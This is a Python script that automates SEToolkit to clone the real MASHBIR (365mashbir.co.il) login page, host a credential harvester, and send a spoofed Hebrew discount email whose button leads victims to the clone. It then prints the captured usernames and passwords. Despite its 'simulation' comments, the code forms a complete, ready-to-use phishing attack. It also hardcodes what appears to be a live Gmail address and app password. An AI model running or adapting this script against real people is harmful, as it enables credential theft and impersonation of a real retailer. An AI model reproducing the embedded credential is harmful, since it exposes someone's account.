#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
monitor_by_phishing_final.py

The script runs SEToolkit which clones the MASHBIR login page locally,
then sends an email (with the button  ‘לעבור לחנות’) to the victim.
When the victim clicks that link, he lands on the cloned page, and submits their email and password,
the script immediately prints those credentials to the terminal

"""

import subprocess
import pexpect
import smtplib
import re
import sys
import time
from threading import Thread

from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart


def get_host_only_ip():
    """
    the function returns the first “host‐only” IP address found under my computer (192.168.56.x).
    If none is found, return the first non‐loopback IPv4 address.
    If no IP is found at all, exit with an error message.
    """
    try:
        result = subprocess.run(
            ["ip", "a"], capture_output=True, text=True, check=True
        )
        output = result.stdout
        # Find IPv4 addresses like “inet 192.168.56.101/24”
        all_ips = re.findall(r"inet (\d+\.\d+\.\d+\.\d+)/\d+", output)

        # Prefer a host‐only address in the 192.168.56.* range
        for ip_addr in all_ips:
            if ip_addr.startswith("192.168.56."):
                return ip_addr

        # Otherwise return the first non‐loopback IP
        if all_ips:
            return all_ips[0]

        print("ERROR: No IPv4 addresses found in `ip a` output.")
        sys.exit(1)

    except subprocess.CalledProcessError as e:
        print("ERROR: Could not run `ip a`:", e)
        sys.exit(1)


def run_setoolkit(url_to_clone: str, postback_ip: str):
    """
      Launch SEToolkit and navigate its menus until we copy the MASHBIR login page
    """

    print(f"[+] Launching SEToolkit to clone: '{url_to_clone}'")
    print(f"    POST‐back IP will be: {postback_ip}")
    cmd = "sudo setoolkit"
    child = pexpect.spawn(cmd, encoding="utf-8", timeout=120)
    child.logfile_read = sys.stdout  # Mirror SEToolkit’s output to your console

    # Step 1: Accept EULA if prompted
    try:
        child.expect_exact("Do you agree to the terms of service [y/n]:", timeout=30)
        child.sendline("y")
    except pexpect.exceptions.TIMEOUT:
        # Already accepted or not prompted
        pass

    # Step 2: Wait for “Select from the menu:”....
    try:
        child.expect("Select from the menu:", timeout=60)
    except pexpect.exceptions.TIMEOUT:
        print("ERROR: 'Select from the menu:' not found in SEToolkit initial menu.")
        child.close()
        sys.exit(1)

    # Step 3: Choose “1” for Spear-Phishing Attack Vectors
    child.sendline("1")

    # Step 4: Wait for the submenu....
    try:
        child.expect("Select from the menu:", timeout=60)
    except pexpect.exceptions.TIMEOUT:
        print("ERROR: Submenu after choosing 1 not found.")
        child.close()
        sys.exit(1)

    # Step 5: Choose “2” for Website Attack Vectors
    child.sendline("2")

    # Step 6: Wait for next prompt....
    try:
        child.expect(">", timeout=30)
    except pexpect.exceptions.TIMEOUT:
        print("ERROR: Next menu after choosing 2 not found.")
        child.close()
        sys.exit(1)

    # Step 7: Choose “3” for Credential Harvester Attack Method
    child.sendline("3")

    # Step 8: Wait again....
    try:
        child.expect(">", timeout=30)
    except pexpect.exceptions.TIMEOUT:
        print("ERROR: Next menu after choosing 3 not found.")
        child.close()
        sys.exit(1)

    # Step 9: Choose “2” for Site Cloner
    child.sendline("2")

    # Step 10: Enter the POST-back IP when prompted
    try:
        child.expect_exact("IP address for the POST back", timeout=60)
        child.sendline(postback_ip)
    except pexpect.exceptions.TIMEOUT:
        print("ERROR: 'IP address for the POST back' prompt not found.")
        child.close()
        sys.exit(1)

    # Step 11: Wait for the next prompt before sending the URL....
    try:
        child.expect(">", timeout=60)
    except pexpect.exceptions.TIMEOUT:
        print("ERROR: Menu after entering IP was not found.")
        child.close()
        sys.exit(1)

    # Step 12: Enter the URL to clone
    child.sendline(url_to_clone)

    # Step 13: Wait for “Credential Harvester is running on port 80”....
    try:
        child.expect_exact("Credential Harvester is running on port 80", timeout=60)
        print("[+] SEToolkit successfully cloned the site, and the local server is running on port 80!")
    except pexpect.exceptions.TIMEOUT:
        print("ERROR: Did not detect 'Credential Harvester is running on port 80'. Clone may have failed.")
        child.close()
        sys.exit(1)

    # Return the pexpect child so we can monitor for “WE GOT A HIT!”
    return child


def monitor_pexpect(child):
    """
     we are in infinit loop until we get the credentials and then we print them.
    """
    print("[*] Watching SEToolkit’s output for 'WE GOT A HIT!' ...")
    while True:
        try:
            # Wait until SEToolkit prints “WE GOT A HIT!”
            child.expect_exact("WE GOT A HIT!", timeout=None)
            # Read the next line, which usually has "username=...&password=..."
            creds_line = child.readline().strip()
            print("\n\n===== >>> Received credentials! <<< =====")
            print(f"{creds_line}\n")
            print("==========================================\n")
        except pexpect.exceptions.EOF:
            print("[*] SEToolkit process ended (EOF). Stopping monitor.")
            break

def tail_log_file(path_to_log):
    """
    the function monitors the log file and as soon as a new line added with credentials
    it prints it on screen
    """
    print(f"[*] Tailing log file: {path_to_log}")
    seen = set()
    while True:
        try:
            with open(path_to_log, "r", encoding="utf-8", errors="ignore") as logf:
                for line in logf:
                    line = line.strip()
                    if not line:
                        continue
                    if line not in seen:
                        seen.add(line)
                        print(f"[LOG] Captured credential: {line}")
        except FileNotFoundError:
            # The file may not exist yet; just loop until it does
            pass

        time.sleep(2)
        

def send_email_html(
    smtp_server: str,
    smtp_port: int,
    smtp_user: str,
    smtp_password: str,
    from_addr: str,
    to_addrs: list[str],
    subject: str,
    link_url: str,
):
    """
    the function send HTML email with a clickable link.
    - smtp_server, smtp_port: SMTP settings (e.g. "smtp.gmail.com", 587)
    - smtp_user: Full Gmail address (the account that has App Password enabled)
    - smtp_password: The 16-character App Password for smtp_user
    - from_addr: Must match smtp_user
    - to_addrs: List of recipient email addresses
    - subject: Email subject line
    - link_url: The HTTPS or HTTP URL to the cloned MASHBIR site (e.g., "http://192.168.56.*/365mashbir.co.il/account/login")
    """

    msg = MIMEMultipart("alternative")
    msg["From"] = "MASHBIR DEALS"
    msg["To"] = ", ".join(to_addrs)
    msg["Subject"] = subject

    # Plain‐text version (for email clients that do not render HTML)
    text_body = (
        "Hello,\n\n"
        "You have a 20% discount on your first order at MASHBIR! Copy and paste the URL below into your browser:\n\n"
        f"{link_url}\n\n"
        "-- The MASHBIR Team\n"
    )

    # HTML version (with a clickable link)  {link_url}
    html_body = f"""
    <html>
      <body style="direction: rtl; font-family: Arial, sans-serif; color: #333333; background-color: #f9f9f9; margin: 0; padding: 0;">
    <table width="100%" height="100%" cellpadding="0" cellspacing="0" border="0">
        <tr>
            <td align="center" valign="top" style="padding: 40px 20px;">
                <table width="100%" max-width="600" style="background-color: #ffffff; padding: 30px; border-radius: 10px; box-shadow: 0 0 10px rgba(0,0,0,0.05); text-align: center;">
                    <tr>
                        <td>
                            <!-- LOGO -->
                            <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/9/95/MASHBIR.svg/2560px-MASHBIR.svg.png" alt="לוגו משביר" style="max-width: 200px; height: auto; margin-bottom: 20px;">
                            
                            <h1 style="margin-top: 0;">המתנה שלך - 20% הנחה בקנייה ראשונה 🚀</h1>

                            <p style="font-size: 18px;">
                               הכירו את MASHBIR – רשת ותיקה ואמינה שמתחדשת עם אתר אונליין חדש!

                            </p>

                            <p style="font-size: 18px;">
                               זה הזמן ליהנות מחוויית קנייה חדשה – בלחיצה אחת!
                            </p>

                            <p style="margin-top: 30px;">
                                <a href="{link_url}" style="background-color: #ff6f61; color: white; padding: 14px 28px; text-decoration: none; border-radius: 6px; font-size: 16px; display: inline-block;">
                                    לעבור לחנות
                                </a>
                            </p>
                        </td>
                    </tr>
                </table>
            </td>
        </tr>
    </table>
      </body>
    </html>
    """

    # Attach both the plain‐text and HTML versions
    part_text = MIMEText(text_body, "plain", "utf-8")
    part_html = MIMEText(html_body, "html", "utf-8")
    msg.attach(part_text)
    msg.attach(part_html)

    try:
        server = smtplib.SMTP(smtp_server, smtp_port)
        server.ehlo()
        server.starttls()
        server.login(smtp_user, smtp_password)
        server.sendmail(from_addr, to_addrs, msg.as_string())
        server.quit()
        print(f"[+] Email successfully sent to {to_addrs}")
    except Exception as e:
        print("ERROR: Failed to send email:", e)


def main():
    # The real MASHBIR URL that SEToolkit will clone
    url_to_clone = "https://365mashbir.co.il/account/login"

    # Determine the local IP address (prefer 192.168.56.x if present)
    postback_ip = get_host_only_ip()

    # Path to the harvester log file, where credentials get appended
    path_to_log = "/var/www/html/harvester.txt"

    # SMTP (Gmail) settings
    smtp_server = "smtp.gmail.com"
    smtp_port = 587
    smtp_user = "ysms89110@gmail.com"         # <-- replace with your Gmail address
    smtp_password = "elqv wmuw dmfs ojlg"         # <-- replace with your 16‐char App Password
    from_addr = "MASHBIR DEALS"
    to_addrs = [smtp_user]                     # Sending yourself for testing

    # Launch SEToolkit
    child = run_setoolkit(url_to_clone, postback_ip)

    # Start with background thread:
    #    monitor_pexpect: watches SEToolkit’s stdout for “WE GOT A HIT!”
    
    t1 = Thread(target=monitor_pexpect, args=(child,), daemon=True)
    t1.start()

    t2 = Thread(target=tail_log_file, args=(path_to_log,), daemon=True)
    t2.start()

    # Build the “nice” phishing link (with the correct cloned‐site folder name).
   
    forged_link = f"http://{postback_ip}/"
    

    subject = "MASHBIR | המתנה שלך - 20% הנחה בקנייה ראשונה"
    print(f"[+] Sending phishing email with link → {forged_link}")
    send_email_html(
        smtp_server=smtp_server,
        smtp_port=smtp_port,
        smtp_user=smtp_user,
        smtp_password=smtp_password,
        from_addr=from_addr,
        to_addrs=to_addrs,
        subject=subject,
        link_url=forged_link,
    )

    print("\n[*] Simulation running... press Ctrl+C to stop.")
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[!] User requested shutdown. Sending Ctrl+C to SEToolkit.")
        try:
            child.sendline("\x03")  # Send Ctrl+C to SEToolkit process
            child.close()
        except Exception:
            pass
        sys.exit(0)


if __name__ == "__main__":
    main()


